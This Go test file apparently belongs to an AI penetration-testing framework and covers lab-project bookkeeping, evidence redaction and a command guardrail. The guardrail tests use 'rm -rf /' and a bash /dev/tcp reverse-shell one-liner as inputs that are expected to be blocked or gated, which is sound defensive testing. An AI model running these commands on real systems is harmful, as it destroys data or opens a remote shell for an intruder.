package labgraph

import (
	"context"
	"errors"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"AIxVuln/evidence"
	"AIxVuln/graph"
	"AIxVuln/safety"
)

type fakeGuardrail struct {
	class      safety.CommandClass
	confidence float64
	err        error
	calls      int
}

func (f *fakeGuardrail) Classify(ctx context.Context, command string) (safety.CommandClass, float64, error) {
	f.calls++
	return f.class, f.confidence, f.err
}

func openTestStore(t *testing.T) *graph.Store {
	t.Helper()
	st, err := graph.Open(filepath.Join(t.TempDir(), "graph.db"))
	if err != nil {
		t.Fatalf("open graph: %v", err)
	}
	t.Cleanup(func() { _ = st.Close() })
	return st
}

func TestEnsureProjectCreatesGeneralProjectAndHintsOnce(t *testing.T) {
	st := openTestStore(t)
	Configure(Config{Client: st})
	t.Cleanup(Reset)

	ctx := context.Background()
	id, err := EnsureProject(ctx, Spec{
		ID:               "lab-1",
		Title:            "通用靶标",
		Origin:           "lab:blackbox",
		Goal:             "完成全流程渗透验证",
		BootstrapEnabled: true,
		Hints:            []string{"目标概览：HTTP 服务", "共享沙箱已启动"},
	})
	if err != nil {
		t.Fatalf("EnsureProject: %v", err)
	}
	if id != "lab-1" {
		t.Fatalf("id = %q, want lab-1", id)
	}

	// Second call must be idempotent and must not duplicate hints.
	if _, err := EnsureProject(ctx, Spec{
		ID:               "lab-1",
		Title:            "changed",
		Origin:           "lab:blackbox",
		Goal:             "other goal",
		BootstrapEnabled: true,
		Hints:            []string{"目标概览：HTTP 服务", "新增提示"},
	}); err != nil {
		t.Fatalf("EnsureProject second call: %v", err)
	}

	p, err := st.GetProject(ctx, "lab-1")
	if err != nil {
		t.Fatalf("GetProject: %v", err)
	}
	if p.Title != "通用靶标" || p.Origin != "lab:blackbox" || p.Goal != "完成全流程渗透验证" || !p.BootstrapEnabled {
		t.Fatalf("unexpected project: %+v", p)
	}
	export, err := st.ExportYAML(ctx, "lab-1")
	if err != nil {
		t.Fatalf("ExportYAML: %v", err)
	}
	if got := strings.Count(export, "目标概览：HTTP 服务"); got != 1 {
		t.Fatalf("hint duplicated %d times:\n%s", got, export)
	}
	if !strings.Contains(export, "新增提示") {
		t.Fatalf("missing new hint:\n%s", export)
	}
}

func TestEnsureProjectDedupesMultilineHints(t *testing.T) {
	st := openTestStore(t)
	Configure(Config{Client: st})
	t.Cleanup(Reset)
	ctx := context.Background()
	multiline := "项目概览：\n第一行说明\n第二行说明"
	spec := Spec{
		ID: "lab-multiline", Title: "t", Origin: "lab:blackbox", Goal: "g",
		Hints: []string{multiline},
	}
	if _, err := EnsureProject(ctx, spec); err != nil {
		t.Fatalf("EnsureProject: %v", err)
	}
	if _, err := EnsureProject(ctx, spec); err != nil {
		t.Fatalf("EnsureProject second: %v", err)
	}
	export, err := st.ExportYAML(ctx, "lab-multiline")
	if err != nil {
		t.Fatalf("ExportYAML: %v", err)
	}
	if got := strings.Count(export, "第一行说明"); got != 1 {
		t.Fatalf("multiline hint duplicated %d times:\n%s", got, export)
	}
}

func TestEnsureProjectRequiresConfiguredClient(t *testing.T) {
	Reset()
	if _, err := EnsureProject(context.Background(), Spec{ID: "x", Title: "t", Origin: "o", Goal: "g"}); err == nil {
		t.Fatal("expected error when labgraph is not configured")
	}
}

func TestGuardCommandFailClosed(t *testing.T) {
	t.Run("forbidden", func(t *testing.T) {
		Configure(Config{EngagementMode: "validation", Checker: &safety.Checker{Guardrail: &fakeGuardrail{class: safety.ClassForbidden}}})
		t.Cleanup(Reset)
		err := GuardCommand(context.Background(), "rm -rf /")
		if !errors.Is(err, safety.ErrForbidden) {
			t.Fatalf("err = %v, want ErrForbidden", err)
		}
	})
	t.Run("approval", func(t *testing.T) {
		Configure(Config{EngagementMode: "validation", Checker: &safety.Checker{Guardrail: &fakeGuardrail{class: safety.ClassApproval}}})
		t.Cleanup(Reset)
		err := GuardCommand(context.Background(), "nmap -sV target")
		if !errors.Is(err, safety.ErrNeedsApproval) {
			t.Fatalf("err = %v, want ErrNeedsApproval", err)
		}
	})
	t.Run("missing guardrail fails closed", func(t *testing.T) {
		Configure(Config{EngagementMode: "validation", Checker: &safety.Checker{}})
		t.Cleanup(Reset)
		if err := GuardCommand(context.Background(), "ls"); !errors.Is(err, safety.ErrNeedsApproval) {
			t.Fatalf("err = %v, want ErrNeedsApproval", err)
		}
	})
	t.Run("safe", func(t *testing.T) {
		g := &fakeGuardrail{class: safety.ClassSafe, confidence: 0.99}
		Configure(Config{EngagementMode: "validation", Checker: &safety.Checker{Guardrail: g}})
		t.Cleanup(Reset)
		if err := GuardCommand(context.Background(), "ls -la"); err != nil {
			t.Fatalf("GuardCommand: %v", err)
		}
		if g.calls != 1 {
			t.Fatalf("guardrail calls = %d, want 1", g.calls)
		}
	})
	t.Run("poc gate blocks exploit in validation mode", func(t *testing.T) {
		Configure(Config{
			EngagementMode: "validation",
			Checker:        &safety.Checker{Guardrail: &fakeGuardrail{class: safety.ClassSafe, confidence: 0.99}},
			POCGate:        &safety.POCGate{},
		})
		t.Cleanup(Reset)
		err := GuardCommand(context.Background(), "bash -i >& /dev/tcp/127.0.0.1/4444 0>&1")
		if !errors.Is(err, safety.ErrPOCBlocked) {
			t.Fatalf("err = %v, want ErrPOCBlocked", err)
		}
	})
	t.Run("poc gate allows exploit in full mode", func(t *testing.T) {
		Configure(Config{
			EngagementMode: "full",
			Checker:        &safety.Checker{Guardrail: &fakeGuardrail{class: safety.ClassSafe, confidence: 0.99}},
			POCGate:        &safety.POCGate{},
		})
		t.Cleanup(Reset)
		if err := GuardCommand(context.Background(), "bash -i >& /dev/tcp/127.0.0.1/4444 0>&1"); err != nil {
			t.Fatalf("full mode GuardCommand = %v, want nil", err)
		}
	})
	t.Run("unconfigured passes through", func(t *testing.T) {
		Reset()
		if err := GuardCommand(context.Background(), "anything"); err != nil {
			t.Fatalf("unconfigured GuardCommand = %v, want nil", err)
		}
	})
}

func TestAdmitPOCFailClosed(t *testing.T) {
	Configure(Config{EngagementMode: "validation"})
	t.Cleanup(Reset)
	if err := AdmitPOC(context.Background(), "poc.py", "print(1)", false); err != nil {
		t.Fatalf("validation POC with nil gate = %v, want nil (default rule classifier allows validation)", err)
	}
	Configure(Config{EngagementMode: ""})
	if err := AdmitPOC(context.Background(), "poc.py", "print(1)", false); !errors.Is(err, safety.ErrPOCBlocked) {
		t.Fatalf("empty engagement mode err = %v, want ErrPOCBlocked", err)
	}
}

func TestRecordObservationExploitAndFinding(t *testing.T) {
	st := openTestStore(t)
	Configure(Config{Client: st})
	t.Cleanup(Reset)
	ctx := context.Background()
	if _, err := EnsureProject(ctx, Spec{ID: "lab-2", Title: "t", Origin: "lab:/src", Goal: "g"}); err != nil {
		t.Fatalf("EnsureProject: %v", err)
	}

	now := time.Now()
	rec, err := evidence.NewRecord("curl -H 'Authorization: Bearer abc' http://127.0.0.1/", "ok", "", "sb-1", 0, now.Add(-time.Second), now)
	if err != nil {
		t.Fatalf("NewRecord: %v", err)
	}
	obs, err := RecordObservation(ctx, "lab-2", rec)
	if err != nil {
		t.Fatalf("RecordObservation: %v", err)
	}
	if obs.Type != "observation" {
		t.Fatalf("observation fact type = %q", obs.Type)
	}
	parsed, ok, err := evidence.Parse(obs.Content)
	if err != nil || !ok {
		t.Fatalf("evidence block missing: ok=%v err=%v", ok, err)
	}
	if parsed.SandboxID != "sb-1" || strings.Contains(obs.Content, "Bearer abc") {
		t.Fatalf("bad evidence fact: %+v", obs)
	}

	idea, err := RecordExploitIdea(ctx, "lab-2", "SQL 注入利用假设")
	if err != nil {
		t.Fatalf("RecordExploitIdea: %v", err)
	}
	if idea.Type != "exploit_idea" {
		t.Fatalf("exploit fact type = %q", idea.Type)
	}
	finding, err := RecordFinding(ctx, "lab-2", "已确认命令执行")
	if err != nil {
		t.Fatalf("RecordFinding: %v", err)
	}
	if finding.Type != "finding" {
		t.Fatalf("finding fact type = %q", finding.Type)
	}

	export, err := st.ExportYAML(ctx, "lab-2")
	if err != nil {
		t.Fatalf("ExportYAML: %v", err)
	}
	for _, want := range []string{"type: observation", "type: exploit_idea", "type: finding", "SQL 注入利用假设", "已确认命令执行"} {
		if !strings.Contains(export, want) {
			t.Fatalf("export missing %q:\n%s", want, export)
		}
	}
	nodes, err := st.Nodes(ctx, "lab-2")
	if err != nil {
		t.Fatalf("Nodes: %v", err)
	}
	for _, n := range nodes {
		if n.Kind == "intent" {
			if n.State != "resolved" {
				t.Fatalf("intent %s left unresolved: %+v", n.ID, n)
			}
		}
	}
}

func TestRecordObservationRejectsInvalid(t *testing.T) {
	st := openTestStore(t)
	Configure(Config{Client: st})
	t.Cleanup(Reset)
	ctx := context.Background()
	if _, err := EnsureProject(ctx, Spec{ID: "lab-3", Title: "t", Origin: "o", Goal: "g"}); err != nil {
		t.Fatalf("EnsureProject: %v", err)
	}
	if _, err := RecordObservation(ctx, "lab-3", evidence.Record{}); !errors.Is(err, evidence.ErrInvalid) {
		t.Fatalf("err = %v, want ErrInvalid", err)
	}
}
